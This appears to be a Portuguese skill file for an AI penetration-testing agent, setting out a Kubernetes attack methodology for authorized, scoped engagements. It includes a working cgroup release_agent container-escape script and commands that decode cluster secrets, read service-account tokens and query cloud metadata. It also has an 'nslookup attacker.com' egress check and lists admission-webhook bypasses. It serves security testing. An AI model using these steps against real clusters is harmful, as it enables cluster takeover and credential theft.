---
name: kubernetes
description: Teste de segurança em cluster Kubernetes - RBAC, exposição de API server/kubelet/etcd, escape de container, network policy, segredos e supply chain, com foco em encadear achados até a tomada do cluster
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
---

# Teste de Segurança em Kubernetes

> Uso autorizado apenas. Nada aqui se aplica fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo = pare.

## Quando usar
Em avaliações de cluster Kubernetes com acesso direto: RBAC, exposição de API, escape de container, network policy, segredos e supply chain. Para acesso a Kubernetes mediado por SSRF, veja a skill ssrf.

## Pré-requisitos / escopo
- Engajamento com escopo e autorização válidos (``anubis.guard.scope``); o alvo
  precisa estar in-scope antes de qualquer comando.
- Sandbox ativo; proxy de evidência de pé quando houver tráfego HTTP.
- Perfil de ruído e budget definidos (``quiet``/``balanced``/``aggressive``).

## Procedimento
Um cluster expõe superfície por API server, kubelet, etcd e config de workload. Má configuração em RBAC, network policy e security context é comum e tende a encadear em escalação de privilégio, movimento lateral e tomada do cluster. O método abaixo parte do contexto de auth que você tem e escala metodicamente.

### Superfície de ataque

**Componentes**
- API server (porta 6443 ou 443, em geral)
- API do kubelet (10250 autenticada, 10255 read-only depreciada)
- etcd (2379/2380, guarda todo o estado do cluster, segredos inclusive)
- Endpoints de metadata do provedor de nuvem alcançáveis dos pods
- Container runtimes (containerd, CRI-O) via acesso ao socket
- Sidecars de service mesh e ingress controllers

**Pontos de entrada**
- API server exposto com auth fraca ou anônima
- Pod comprometido com token de service account montado
- Runner de CI/CD com credencial de cluster (kubeconfig, tokens IRSA)
- UIs de gestão expostas (Kubernetes Dashboard, Rancher, ArgoCD)
- Acesso no nível do node via SSH, metadata de instância de nuvem ou escape de container

**Métodos de autenticação**
- Tokens de service account (em `/var/run/secrets/kubernetes.io/serviceaccount/token`)
- Certificados de cliente (kubeconfig, comuns em CI/CD, home dirs, storage de nuvem)
- Tokens OIDC, tokens de webhook, mapeamento IAM-para-K8s do provedor (EKS IRSA, GKE Workload Identity)
- Acesso anônimo (habilitado por default; requisição não autenticada vira `system:anonymous` / `system:unauthenticated`, com apenas as permissões RBAC explicitamente vinculadas, como roles públicas de discovery/info)

### Vulnerabilidades principais

#### RBAC mal configurado

- Verbs ou resources curinga em binding de ClusterRole/Role: `verbs: ["*"]`, `resources: ["*"]`
- `cluster-admin` vinculado a service account que não precisa
- Pods com `automountServiceAccountToken: true` (o default) sem necessidade de acesso à API
- Grupo `system:anonymous` ou `system:unauthenticated` vinculado a role permissiva
- Roles que concedem os verbs `escalate`, `bind` ou `impersonate`

**Teste:**
```
kubectl auth can-i --list
kubectl auth can-i create pods --as=system:serviceaccount:default:default
kubectl get clusterrolebindings -o json | jq '.items[] | select(.subjects[]?.name == "system:anonymous")'
```

#### APIs expostas

- API server com `--anonymous-auth=true` e RBAC permissivo para anônimos
- Porta read-only 10255 do kubelet servindo `/pods`, `/spec`, `/stats`
- etcd sem autenticação por certificado: `etcdctl get / --prefix --keys-only`
- Kubernetes Dashboard com skip-login ou token default
- Endpoints de métrica (`/metrics`, `/debug/pprof`) vazando estado interno

**Teste:**
```
curl -sk https://<api-server>:6443/api/v1/namespaces
curl -s http://<node-ip>:10255/pods
curl -s http://<node-ip>:10255/metrics
```

#### Escape de container

- `privileged: true` no securityContext concede todas as capabilities Linux e acesso a devices
- `hostPID: true` abre `/proc` dos processos do host e `nsenter` para o namespace do host
- `hostNetwork: true` coloca o pod na stack de rede do host
- Socket de Docker/containerd montado (`/var/run/docker.sock`, `/run/containerd/containerd.sock`)
- `CAP_SYS_ADMIN` + AppArmor unconfined habilita escape de mount namespace via cgroup release_agent
- Mount `hostPath` gravável para `/`, `/etc` ou `/var/run`

**Teste:**
```
# Verifica se roda privilegiado
cat /proc/1/status | grep -i cap
# Lista processos do host via hostPID
ls /proc/*/cmdline 2>/dev/null | head -20
# Verifica sockets montados
ls -la /var/run/docker.sock /run/containerd/containerd.sock 2>/dev/null
# Escape por cgroup v1 release_agent (privileged + CAP_SYS_ADMIN)
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp && mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
host_path=$(sed -n 's/.*upperdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/exploit.sh" > /tmp/cgrp/release_agent
echo '#!/bin/sh' > /exploit.sh && echo "ps aux > $host_path/out" >> /exploit.sh && chmod +x /exploit.sh
sh -c 'echo $$ > /tmp/cgrp/x/cgroup.procs'
```

#### Lacunas de network policy

- Sem objeto NetworkPolicy, todo tráfego pod-a-pod é permitido por default
- Policy de egress ausente, deixando pods alcançarem metadata da nuvem, C2 externo ou serviço interno
- Policy que seleciona por label de namespace mas ignora label-squatting
- DNS (porta 53 UDP/TCP) frequentemente isento das regras de egress, viabilizando DNS tunneling

**Teste:**
```
kubectl get networkpolicies --all-namespaces
# De dentro de um pod, testa alcance lateral
curl -s http://<other-pod-ip>:<port>/
curl -s http://169.254.169.254/latest/meta-data/
nslookup attacker.com
```

#### Gestão de segredos

- Segredos em base64 no etcd (não criptografados em repouso por default)
- Segredos injetados por variáveis de ambiente (visíveis em `/proc/*/environ`, `docker inspect`, crash dumps)
- ConfigMaps com credencial, API key, connection string
- Token de service account automontado em pod que nunca chama a API
- Segredo de release do Helm com os values completos do chart e credenciais

**Teste:**
```
kubectl get secrets --all-namespaces -o json | jq '.items[].metadata.name'
kubectl get secret <name> -o json | jq '.data | map_values(@base64d)'
env | grep -iE 'password|key|token|secret|credential'
cat /var/run/secrets/kubernetes.io/serviceaccount/token
```

#### Workload mal configurado

- Container rodando como root (`runAsUser: 0` ou sem securityContext)
- Ausência de `readOnlyRootFilesystem: true`
- Sem resource limits (abre exaustão de recurso, DoS noisy neighbor)
- `allowPrivilegeEscalation: true` (o default)
- Ausência de `seccompProfile` ou anotação AppArmor

**Teste:**
```
kubectl get pods -o json | jq '.items[].spec.containers[].securityContext'
kubectl get pods -o json | jq '.items[] | select(.spec.containers[].securityContext.privileged == true) | .metadata.name'
```

#### Riscos de supply chain

- Imagens de registries públicos sem pin por digest (a tag `:latest` é mutável)
- Sem assinatura de imagem ou admission policy (Kyverno, OPA Gatekeeper, Sigstore)
- Init container ou injetor de sidecar puxando imagem não confiável
- Charts Helm de repositório não verificado com hook de post-install
- Pipeline de CI/CD com acesso amplo ao cluster e sem scan de imagem

**Teste:**
```
kubectl get pods -o json | jq '.items[].spec.containers[].image' | grep -v '@sha256'
kubectl get pods -o json | jq '.items[].spec.containers[].image' | grep ':latest'
```

### Técnicas de bypass

**Reuso de token**
- Token de service account de um pod alcança qualquer objeto de API para o qual a SA tenha permissão
- Token de sistema de CI/CD costuma ter acesso amplo (deploy, create, delete)
- Token expirado ainda pode funcionar se a verificação estiver mal configurada

**Manipulação de label**
- Se RBAC ou NetworkPolicy seleciona por label e o atacante define labels no próprio pod, ele fura as restrições
- Label de namespace usado para admission control pode ser manipulado se o atacante tiver `update` em namespaces

**Bypass de admission webhook**
- Requisição dry-run fura webhook mutating
- Alguns webhooks só checam grupos de API específicos, deixando outros sem proteção
- Webhook com `failurePolicy: Ignore` fura a validação em silêncio quando falha

**Acesso direto ao kubelet**
- A API do kubelet na 10250 aceita comandos independentemente do API server
- Alcançando o kubelet de um node, você faz exec em qualquer pod daquele node
- Acesso anônimo ao kubelet: `curl -sk https://<node>:10250/runningpods/`

### Metodologia de teste

1. **Enumerar acesso** - contexto de auth atual: `kubectl auth whoami`, `kubectl auth can-i --list`
2. **Mapear o cluster** - namespaces, pods, services, nodes e labels: `kubectl get all -A`
3. **Checar RBAC** - ClusterRoleBindings e RoleBindings com concessão permissiva demais
4. **Sondar APIs** - alcançabilidade de API server, kubelet, etcd e dashboard a partir do seu contexto
5. **Inspecionar workloads** - securityContext, hostPID/hostNetwork, mounts e tags de imagem
6. **Testar alcance de rede** - de um pod comprometido, sondar outros pods, services, metadata e hosts externos
7. **Extrair segredos** - secrets, env vars, token montado e values de release do Helm
8. **Escalar** - encadear: token de SA + RBAC permissivo -> criar pod privilegiado -> acesso ao node -> cluster-admin
9. **Benchmark** - `kube-bench` (CIS), `kubesec` (hardening de workload), `trivy` (CVE de imagem)

### Validação

1. Provar acesso a recurso além do escopo previsto (leitura de segredo cross-namespace, exec em pod de outro time)
2. Demonstrar o caminho de escalação do acesso inicial até permissão elevada (token de SA -> cluster-admin)
3. Mostrar a extração real de credencial (token, kubeconfig) e verificar que ela concede o nível de acesso alegado
4. Para escape de container, demonstrar leitura do filesystem do host ou visibilidade de processo do host sem ação destrutiva
5. Confirmar lacuna de NetworkPolicy com conexão bem-sucedida cross-namespace ou para endpoint de metadata

### Falsos positivos

- `kubectl auth can-i` devolvendo `yes` para SA restringida por admission controller ou policy OPA
- Porta 10250 do kubelet alcançável mas devolvendo 401/403 (a auth está correta)
- NetworkPolicy ausente num namespace que usa CNI com default-deny (Calico GlobalNetworkPolicy)
- Token de service account montado mas não usado, com admission controller impedindo o abuso
- Imagem com tag `:latest` mas puxada de registry privado com tag imutável habilitada

### Impacto

- Comprometimento total do cluster a partir de um único binding RBAC ou SA mal configurada
- Movimento lateral entre namespaces e workloads via comunicação pod-a-pod
- Comprometimento da conta de nuvem via metadata a partir dos pods (chaves AWS, tokens GCP, MSI Azure)
- Ataque de supply chain via imagem base comprometida ou hook de chart Helm
- Exfiltração de dados de secrets, ConfigMaps e volumes persistentes
- Negação de serviço por exaustão de recurso em cluster sem resource quota

### Dicas práticas

1. Comece por `kubectl auth can-i --list` para entender seu raio de explosão antes de sondar
2. Token de service account em `/var/run/secrets/` é o primeiro pivô de qualquer pod comprometido
3. Teste o endpoint de metadata cedo - credencial de nuvem vinda de pod é o caminho mais rápido para cluster-admin
4. Cheque acesso ao namespace `kube-system` - os controllers ali costumam ter permissão equivalente a cluster-admin
5. A saída do `kube-bench` é barulhenta, mas destaca as falhas de benchmark CIS que mais importam
6. Escape via cgroup release_agent exige `CAP_SYS_ADMIN` (via `privileged: true` ou concessão explícita) mais confinamento AppArmor/seccomp permissivo
7. Segredo de release do Helm (`sh.helm.release.v1.*`) no `kube-system` costuma conter credencial dos values do chart
8. DNS de dentro de um pod revela nomes de serviço: `dig +short SRV *.*.svc.cluster.local`
9. Ao testar RBAC, use impersonation com `--as=` para checar o que outras SAs conseguem fazer

### Resumo

Falhas em Kubernetes quase sempre se encadeiam: um binding de role mal configurado ou uma network policy ausente habilita movimento lateral, que leva à extração de segredos, que leva ao acesso a credencial de nuvem. Teste a cadeia, não achados isolados. Parta do contexto de auth que você tem, enumere o que ele alcança e escale metodicamente.

## Evidência a capturar
- Requisição e resposta HTTP verbatim (par request/response do proxy),
- PoC mínimo executável e os passos exatos de reprodução,
- Resultado observado que prova o impacto (dado vazado, execução, bypass).

## Saída esperada
Findings verificados (status ``verified``/``reproducible``) com severidade, CVSS, classificação OWASP e evidência vinculada.
